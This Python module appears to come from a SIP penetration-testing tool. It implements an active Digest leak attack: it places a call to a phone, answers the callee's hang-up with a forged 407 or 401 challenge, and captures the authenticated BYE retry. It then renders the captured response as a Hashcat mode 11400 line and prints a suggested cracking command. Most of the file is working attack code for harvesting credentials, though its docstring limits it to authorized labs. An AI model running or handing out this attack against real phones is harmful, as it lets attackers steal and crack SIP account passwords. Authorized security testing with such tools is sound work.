"""Active SIP Digest leak test.

The test calls a phone directly, waits for the callee to hang up, answers the
BYE with a ``407 Proxy Authentication Required`` challenge, and records the
phone's authenticated BYE retry.  If the phone returns a Digest response, the
challenge/response is rendered as a Hashcat mode 11400 line.

This is an authorized-lab test.  It changes the state of a real call and must
only be used against equipment you are allowed to test.
"""

from __future__ import annotations

import secrets
import time
from dataclasses import dataclass, field
from pathlib import Path

from . import actions, capture, digest, ui
from .dialogs import CaptureState
from .sipmsg import (
    SipMessage,
    build_response,
    new_tag,
    parse_sip,
)


@dataclass
class LeakMessage:
    """One SIP message captured during the test."""

    timestamp: float
    direction: str          # "sent" or "received"
    message: SipMessage

    @property
    def text(self) -> str:
        return self.message.text

    @property
    def summary(self) -> str:
        return self.message.summary()


@dataclass
class LeakResult:
    """Outcome of one active Digest leak test."""

    host: str
    port: int
    ext: str
    realm: str
    challenge_code: int
    challenge_header: str
    challenge_nonce: str
    wait: float
    auth_wait: float
    messages: list[LeakMessage] = field(default_factory=list)
    call: actions.CallResult | None = None
    record: digest.DigestRecord | None = None
    hashcat: str | None = None
    status: str = "INCONCLUSIVE"
    reason: str = ""
    bye_received: bool = False
    authenticated_bye: bool = False
    challenge_sent: bool = False
    started_at: float = 0.0
    ended_at: float = 0.0
    pcap_path: str = ""
    extra: dict[str, object] = field(default_factory=dict)

    @property
    def duration(self) -> float:
        return max(0.0, self.ended_at - self.started_at)

    @property
    def vulnerable(self) -> bool:
        return self.status == "VULNERABLE"

    def to_dict(self) -> dict[str, object]:
        return {
            "target": f"{self.host}:{self.port}",
            "ext": self.ext,
            "realm": self.realm,
            "challenge": self.challenge_code,
            "challenge_header": self.challenge_header,
            "nonce": self.challenge_nonce,
            "wait": self.wait,
            "auth_wait": self.auth_wait,
            "status": self.status,
            "vulnerable": self.vulnerable,
            "reason": self.reason,
            "bye_received": self.bye_received,
            "authenticated_bye": self.authenticated_bye,
            "challenge_sent": self.challenge_sent,
            "hashcat": self.hashcat,
            "digest": self.record.to_dict() if self.record else None,
            "messages": [
                {
                    "time": item.timestamp,
                    "direction": item.direction,
                    "summary": item.summary,
                    "raw": item.text,
                }
                for item in self.messages
            ],
            "pcap": self.pcap_path,
            "extra": self.extra,
        }


def build_challenge(challenge_code: int, realm: str,
                    nonce: str) -> tuple[str, str]:
    """Return ``(header_name, header_value)`` for a Digest challenge."""
    if challenge_code == 401:
        header_name = "WWW-Authenticate"
    else:
        header_name = "Proxy-Authenticate"
    escaped = realm.replace('"', '\\"')
    value = (f'Digest realm="{escaped}", nonce="{nonce}", '
             f'algorithm=MD5, qop="auth"')
    return header_name, value


def _clock(timestamp: float) -> str:
    if not timestamp:
        return "-"
    return (time.strftime("%H:%M:%S", time.localtime(timestamp))
            + f".{int((timestamp % 1) * 1000):03d}")


def _send_response(client: actions.SipClient, request: SipMessage, code: int,
                   extra_headers: list[tuple[str, str]] | None = None) -> str:
    text = build_response(
        request, code, extra_headers=extra_headers,
        to_tag=request.to_tag or new_tag(),
    )
    client.send_to(text, (request.src, request.src_port))
    return text


def _classify(messages: list[LeakMessage], *, nonce: str,
              bye_received: bool, authenticated_bye: bool,
              challenge_sent: bool) -> tuple[digest.DigestRecord | None,
                                             str, str]:
    """Build a Digest record and decide the test result."""
    state = CaptureState(source="digest-leak")
    for item in sorted(messages, key=lambda entry: entry.message.timestamp):
        state.ingest_sip(item.message)
    records = digest.collect_digest_records(state, include_unconfirmed=True)
    record = next((item for item in records if item.method == "BYE"), None)
    if record is not None and nonce and record.nonce and record.nonce != nonce:
        # A Digest for a different challenge is not evidence for this test.
        record = None

    if authenticated_bye:
        if record is None:
            return (None, "UNSUPPORTED",
                    "an authenticated BYE was captured, but no complete "
                    "Digest record could be built")
        if not record.supported:
            return record, "UNSUPPORTED", record.reason
        reason = ("the phone returned a Digest response to the challenge"
                  if challenge_sent else
                  "the phone sent an authenticated BYE without a challenge")
        return record, "VULNERABLE", reason
    if bye_received:
        reason = ("the phone did not retry BYE with Digest credentials"
                  if challenge_sent else
                  "the phone sent BYE but no challenge was sent")
        return record, "NOT VULNERABLE", reason
    return (record, "INCONCLUSIVE",
            "no BYE was received before the wait timer expired")


def run_digest_leak(
    *,
    host: str,
    port: int = 5060,
    ext: str,
    from_user: str = "sipx",
    from_display: str | None = None,
    extra_headers: list[tuple[str, str]] | None = None,
    domain: str | None = None,
    realm: str | None = None,
    challenge_code: int = 407,
    wait: float = 60.0,
    auth_wait: float = 10.0,
    nonce: str | None = None,
    credentials: actions.Credentials | None = None,
    user_agent: str = "SIPX/1.0",
    timeout: float = 8.0,
    pcap_path: str | None = None,
    dry_run: bool = False,
    live: bool = True,
) -> LeakResult:
    """Run the active Digest leak test against one phone."""
    if challenge_code not in (401, 407):
        raise ValueError("challenge_code must be 401 or 407")
    if wait <= 0:
        raise ValueError("wait must be greater than zero")
    if auth_wait <= 0:
        raise ValueError("auth_wait must be greater than zero")

    realm = realm or domain or "sipx"
    nonce_value = (nonce or secrets.token_hex(16)).replace("\r", "")
    nonce_value = nonce_value.replace("\n", "").replace('"', "")
    challenge_header, challenge_value = build_challenge(
        challenge_code, realm, nonce_value)

    messages: list[LeakMessage] = []

    def on_message(direction: str, msg: SipMessage) -> None:
        messages.append(LeakMessage(
            timestamp=msg.timestamp or time.time(),
            direction=direction,
            message=msg,
        ))
        if live:
            arrow = (ui.C.green("[=>]") if direction == "sent"
                     else ui.C.cyan("[<=]"))
            print(f"  {ui.C.grey(_clock(msg.timestamp))} {arrow} "
                  f"{ui.C.bold(msg.summary())}")

    state: dict[str, object] = {
        "bye": None,
        "auth_bye": None,
        "challenge_sent": False,
    }

    def handle_bye(client: actions.SipClient, bye: SipMessage,
                   responses: list[SipMessage]) -> None:
        """Challenge an unauthenticated BYE and wait for the authenticated retry."""
        state["bye"] = bye
        if bye.get("Proxy-Authorization") or bye.get("Authorization"):
            # Some phones authenticate the first BYE; keep the result useful.
            state["auth_bye"] = bye
            _send_response(client, bye, 200)
            return

        state["challenge_sent"] = True
        _send_response(client, bye, challenge_code,
                       [(challenge_header, challenge_value)])

        deadline = time.monotonic() + auth_wait
        while time.monotonic() < deadline:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            msg = client.recv_one(max(0.05, remaining))
            if msg is None:
                continue
            if not (msg.is_request and msg.method == "BYE"
                    and (msg.call_id or "") == (bye.call_id or "")):
                continue
            responses.append(msg)
            if msg.get("Proxy-Authorization") or msg.get("Authorization"):
                state["auth_bye"] = msg
                _send_response(client, msg, 200)
                return
            # The phone may retransmit the unauthenticated BYE; challenge it
            # again instead of leaving the transaction unanswered.
            state["challenge_sent"] = True
            _send_response(client, msg, challenge_code,
                           [(challenge_header, challenge_value)])

    started_at = time.time()
    call = actions.place_call(
        host=host, port=port, ext=ext, from_user=from_user,
        from_display=from_display, extra_headers=extra_headers,
        domain=domain, credentials=credentials,
        duration=max(0.1, wait), timeout=timeout,
        user_agent_value=user_agent,
        on_message=on_message,
        on_server_bye=handle_bye,
        dry_run=dry_run,
    )
    ended_at = time.time()
    if dry_run and call.request and not messages:
        preview = parse_sip(call.request, src="local", dst=host,
                            src_port=0, dst_port=port,
                            timestamp=ended_at)
        if preview is not None:
            messages.append(LeakMessage(ended_at, "sent", preview))

    result = LeakResult(
        host=host, port=port, ext=ext, realm=realm,
        challenge_code=challenge_code,
        challenge_header=challenge_header,
        challenge_nonce=nonce_value,
        wait=wait, auth_wait=auth_wait,
        messages=messages, call=call,
        started_at=started_at, ended_at=ended_at,
        bye_received=state["bye"] is not None,
        authenticated_bye=state["auth_bye"] is not None,
        challenge_sent=bool(state["challenge_sent"]),
    )

    if dry_run:
        result.status = "DRY-RUN"
        result.reason = "no SIP packets were sent"
        return result

    result.record, result.status, result.reason = _classify(
        messages,
        nonce=nonce_value,
        bye_received=result.bye_received,
        authenticated_bye=result.authenticated_bye,
        challenge_sent=result.challenge_sent,
    )
    if result.record is not None and result.record.supported:
        result.hashcat = digest.hashcat_line(result.record)

    if result.status == "INCONCLUSIVE" and result.call is not None:
        final = result.call.final
        if final is not None and (final.status_code or 0) >= 400:
            result.reason = (f"the INVITE failed with {final.summary()}; "
                             "there was no BYE to challenge")

    if pcap_path and messages:
        try:
            target = Path(pcap_path)
            target.parent.mkdir(parents=True, exist_ok=True)
            capture.write_sip_pcap(target, [
                (item.message.timestamp, item.message.src, item.message.dst,
                 item.message.src_port, item.message.dst_port, item.message.raw)
                for item in messages
            ])
            result.pcap_path = str(target)
        except Exception as exc:  # optional dependency / permissions
            result.extra["pcap_error"] = f"{type(exc).__name__}: {exc}"

    return result


def _status_line(result: LeakResult) -> str:
    if result.status == "VULNERABLE":
        return (ui.C.green(ui.C.bold("VULNERABLE"))
                + ui.C.green(" - Digest returned by the phone"))
    if result.status == "NOT VULNERABLE":
        return (ui.C.yellow(ui.C.bold("NOT VULNERABLE"))
                + ui.C.yellow(" - no Digest returned after the challenge"))
    if result.status == "UNSUPPORTED":
        return (ui.C.yellow(ui.C.bold("UNSUPPORTED DIGEST"))
                + ui.C.yellow(" - a Digest was returned, but mode 11400 cannot use it"))
    if result.status == "DRY-RUN":
        return ui.C.grey(ui.C.bold("DRY-RUN")) + ui.C.grey(" - nothing was sent")
    return (ui.C.red(ui.C.bold("INCONCLUSIVE"))
            + ui.C.red(" - no BYE was received before the timeout"))


def render_result(result: LeakResult, *, show_messages: bool = True,
                  show_all_messages: bool = False) -> str:
    """Render a leak test in the usual SIPX report style."""
    reason = "Proxy Authentication Required" if result.challenge_code == 407 \
        else "Unauthorized"
    lines = [ui.section("SIP Digest leak test")]
    lines.append(ui.kv("target", f"{result.host}:{result.port}  ext={result.ext}"))
    lines.append(ui.kv("challenge", f"{result.challenge_code} {reason}  "
                                    f"({result.challenge_header})"))
    lines.append(ui.kv("realm", result.realm))
    lines.append(ui.kv("wait", f"{result.wait:g}s for BYE, "
                               f"{result.auth_wait:g}s for the authenticated retry"))
    lines.append(ui.kv("result", _status_line(result)))
    if result.reason:
        lines.append(ui.kv("reason", result.reason))

    if result.messages:
        lines.append(ui.section("Message sequence"))
        lines.append(ui.table(
            ["time", "dir", "message"],
            [[_clock(item.timestamp),
              "=>" if item.direction == "sent" else "<=",
              item.summary] for item in result.messages],
            max_widths=[13, 4, 90],
        ))

    if show_messages:
        for item in result.messages:
            msg = item.message
            if (not show_all_messages and msg.is_response
                    and (msg.status_code or 0) < 200):
                continue
            title = ("sent" if item.direction == "sent" else "received")
            lines.append("")
            lines.append(ui.message_preview(
                msg.text, title=f"{title} {msg.summary()}"))

    if result.record is not None:
        record = result.record
        lines.append(ui.section("Digest record"))
        lines.append(ui.table(
            ["field", "value"],
            [
                ["username", record.username],
                ["realm", record.realm],
                ["method", record.method],
                ["uri", record.uri],
                ["nonce", record.nonce],
                ["qop", record.qop or "-"],
                ["algorithm", record.algorithm],
                ["response", record.response],
                ["status", record.status_text],
            ],
            max_widths=[12, 90],
        ))

    if result.hashcat:
        lines.append(ui.section("Hashcat mode 11400"))
        lines.append("  " + ui.C.bold(result.hashcat))
        lines.append(ui.C.grey(
            "  Save with --hashcat-out <file>; verify with "
            "'hashcat -m 11400 <file> <wordlist>'."))
    elif result.status == "VULNERABLE":
        lines.append(ui.C.yellow(
            "  A Digest was captured, but it is not usable by mode 11400."))
    else:
        lines.append(ui.C.grey("  No Hashcat line was generated."))

    if result.pcap_path:
        lines.append(ui.C.grey(f"  SIP conversation saved: {result.pcap_path}"))
    if "pcap_error" in result.extra:
        lines.append(ui.C.yellow(f"  pcap was not saved: {result.extra['pcap_error']}"))
    return "\n".join(lines)
